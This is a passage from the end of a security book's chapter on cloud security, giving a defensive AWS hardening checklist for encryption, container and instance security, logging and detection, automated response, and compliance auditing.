- All data encrypted at rest: SSE-KMS with customer-managed keys, automatic rotation annually
- All data encrypted in transit: TLS 1.2 minimum, TLS 1.3 preferred
- KMS key policies: restrict key usage to specific roles and accounts
- S3 Block Public Access: all four settings, account level
- No storing secrets in environment variables: AWS Secrets Manager with auto-rotation

**Compute Security (EC2/ECS/EKS):**
- Container images: minimal base (distroless), scanned by Trivy in CI, signed with Cosign
- Kubernetes: Pod Security Standards Restricted, Network Policies default-deny, Falco for runtime
- EC2: Systems Manager Session Manager instead of SSH (no inbound SSH ports), AWS Inspector for vulnerability management

**Detection and Response:**
- CloudTrail: multi-region trail, S3 delivery with S3 Object Lock (immutable), CloudWatch Logs
- GuardDuty: all optional modules enabled (S3 protection, EKS runtime, Malware Protection)
- Security Hub: centralize findings from GuardDuty, Inspector, Config, Macie, Access Analyzer
- Custom CloudWatch alarms: root login, CloudTrail changes, IAM policy changes, security group changes
- SIEM integration: ship logs to Splunk/Elastic for correlation
- Automated response: EventBridge → Lambda for auto-remediation of common findings (isolate compromised instance, revoke credentials)

**Compliance and Auditing:**
- AWS Config: all resources tracked, managed rules for CIS AWS Benchmark
- AWS Macie: sensitive data discovery in S3 (PII, credentials, financial data)
- Annual penetration testing (cloud-specific methodology)
- Quarterly access reviews
- Infrastructure as Code only (Terraform/CDK) — no manual console changes in production

---

*End of Chapter 12: Cloud Security*

---

*Next: Chapter 13 — Active Directory Security: Kerberos, BloodHound, and Domain Domination*
